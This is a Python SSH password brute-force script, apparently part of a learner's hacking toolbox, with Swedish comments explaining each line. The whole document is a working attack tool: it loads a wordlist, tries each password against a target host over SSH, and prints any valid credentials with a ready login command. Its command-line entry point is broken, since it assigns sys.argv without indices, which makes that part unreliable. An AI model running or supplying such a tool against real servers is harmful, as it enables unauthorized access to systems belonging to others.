import paramiko #importerar paramiko lib
import sys #importerar sys lib för att hantera systemargument och programavslut

def try_cred(password, target, username, port): #funktion tar input av pass, target, user,port
    ssh = paramiko.SSHClient() #sparar sshclient funktionen av paramiko i ssh variabeln
    ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy()) #policyn kommer automatiskt acceptera unkown keys (ssh clienten brukar fråga vid en ny anslutning)

    try:#försöker utföra koden nedan.
        ssh.connect(target, port=port, username=username, password=password, timeout=5) #connecta via ssh med input av port, target,user, pass och timeout sker på 5sek
        ssh.close() #stänger ssh anslutning
        return True #går ovan kod genom returneras bolean värdet true
    except paramiko.AuthenticationException: #tar emot authexception vilket innebär servern nekade authentiseringen
        return False #tar den emot auth exception so returneras värdet false
    except (paramiko.SSHException, OSError) as e: #tar emot ssh exception och OS error meddelanden som "e" (sshexception är tex unsported algo, medan OSError är en nätverks error tex timeout, connection refused etc.)
        print(f"[!] Connection Error: {e}") #printar ut sparade felmeddelanden som e innehåller
        return False #om except snutten triggras , returnas värdet false.
    
def brute_force_ssh(target, username, wordlist_path, port=22): #funktion för att köra brute force mot ssh med target, user, fillänk och port (standard 22)
    try: #försöker utföra koden nedan för filhantering
        with open(wordlist_path, "r") as f: #öppnar wordlist filen i read-läge och sparar som variabeln f
            passwords = [line.strip() for line in f if line.strip()] #läser in varje rad, tar bort whitespace/newlines och svarar i en lista om raden inte är tom
    except FileNotFoundError: #fångar upp fel om filen inte existerar på angiven sökväg
        print(f"[!] Wordlist Not Found: {wordlist_path}") #printar felmeddelande att filen saknas
        return None #returnerar värdet none eftersom ingen filläsning kunde ske
    print(f"[*] Loaded {len(passwords)} password(s) from {wordlist_path}") #printar status på hur många lösenord som laddades in från filen
    print(f"[*] Target: {target}:{port}") #printar ut målets ip-adress och port
    print(f"[*] Username: {username}\n") #printar ut användarnamnet som testas

    for attempt, password in enumerate(passwords, start=1): #loopar igenom lösenordslistan och räknar varje försök med start på siffran 1 (lagt till saknat kolon)
        print(f"[*] Attempt {attempt}/{len(passwords)}: {password}") #printar aktuellt försöksnummer av totalen samt lösenordet som testas
        if try_cred(password, target, username, port): #anropar try_cred funktionen med rätt ordning på argumenten och kollar om den returnerar true (indenterad in i loopen)
            print(f"\n[+] Password found: {password}") #printar framgångsmeddelande med det hittade lösenordet
            return password #returnerar det fungerande lösenordet och avbryter loopen
    
    print(f"\n[-] Exhausted wordlist. No valid password found.") #printar meddelande om att listan är slut och inget lösenord fungerade
    return None #returnerar värdet none då inget lösenord matchade

def run_ssh_brute(): #funktion som anropas automatiskt när användaren väljer alternativet i Toolbox.py
    print("--- SSH Brute Force Menu ---") #printar en enkel rubrik för verktyget i menyn
    target = input("Enter target IP or hostname: ").strip() #tar emot målets ip eller host via textinmatning och tar bort tomma mellanslag
    username = input("Enter username: ").strip() #tar emot önskat användarnamn via textinmatning och tar bort tomma mellanslag
    wordlist_path = input("Enter wordlist path: ").strip() #tar emot sökvägen till lösenordslistan via textinmatning och tar bort tomma mellanslag
    port_str = input("Enter port (default: 22): ").strip() or "22" #tar emot portnummer som sträng, om användaren trycker enter direkt sätts standardvärdet "22"
    
    try: #försöker konvertera porten till ett heltal
        port = int(port_str) #konverterar den insamlade port-strängen till en integer
    except ValueError: #fångar upp fel om användaren skrev bokstäver istället för siffror
        print("[!] Invalid port number. Using default 22.") #printar felmeddelande att porten var felaktig och varnar att standardport används
        port = 22 #sätter porten till standardvärdet 22 efter misslyckad konvertering

    if not target or not username or not wordlist_path: #kollar om något av de tre obligatoriska fälten lämnades helt tomma
        print("[!] Error: Target, username, and wordlist path are required.") #printar ett felmeddelande att viktig information saknas
        return #avbryter funktionen och hoppar tillbaka till huvudmenyn i Toolbox.py

    result = brute_force_ssh(target, username, wordlist_path, port) #anropar brute force funktionen med de insamlade värdena och sparar svaret i result

    if result: #kollar om result innehåller ett hittat lösenord (om värdet inte är none)
        print(f"\n[*] Valid credentials: {username}:{result}") #printar ut de fungerande inloggningsuppgifterna
        print(f"[*] Connect with: ssh {username}@{target}") #printar färdigt kommando för att ansluta till servern
    else: #om result är none och inget lösenord hittades
        print(f"\n[*] Try a larger wordlist or a different username.") #printar tips om att testa en större ordlista eller annat användarnamn

def main(): #definierar huvudfunktionen där programmet startar
    if len(sys.argv) < 4: #kollar om användaren skickade med färre än 4 argument i terminalen
        print(f"Usage: python3 {sys.argv} <target> <username> <wordlist> [port]") #printar instruktion för hur skriptet ska användas
        print(f"Example: python3 {sys.argv} MACHINE_IP admin passwords.txt 22") #printar ett exempel på hur körningen kan se ut
        sys.exit(1) #avslutar programmet med felkod 1

    target = sys.argv #sparar det första argumentet från terminalen som målets ip-adress
    username = sys.argv #sparar det andra argumentet från terminalen som användarnamn
    wordlist_path = sys.argv #sparar det tredje argumentet från terminalen som sökvägen till lösenordslistan
    port = int(sys.argv) if len(sys.argv) > 4 else 22 #sätter port till argument fyra om det finns (konverterat till int), annars sätts standardport 22

    result = brute_force_ssh(target, username, wordlist_path, port) #anropar brute force funktionen med insamlade argument och sparar svaret i result

    if result: #kollar om result innehåller ett hittat lösenord (om värdet inte är none)
        print(f"\n[*] Valid credentials: {username}:{result}") #printar ut de fungerande inloggningsuppgifterna
        print(f"[*] Connect with: ssh {username}@{target}") #printar färdigt kommando för att ansluta till servern
    else: #om result är none och inget lösenord hittades
        print(f"\n[*] Try a larger wordlist or a different username.") #printar tips om att testa en större ordlista eller annat användarnamn
        
if __name__ == "__main__": #kollar om skriptet körs direkt som huvudprogram istället för att importeras som en modul
    main() #anropar huvudfunktionen för att starta hela skriptet om filen kördes direkt


##Installing Paramiko: Kan installeras via "pip3 install paramiko" alternativt "sudo apt install python3-paramiko" 
## För ubuntu rekommenderas installation via apt.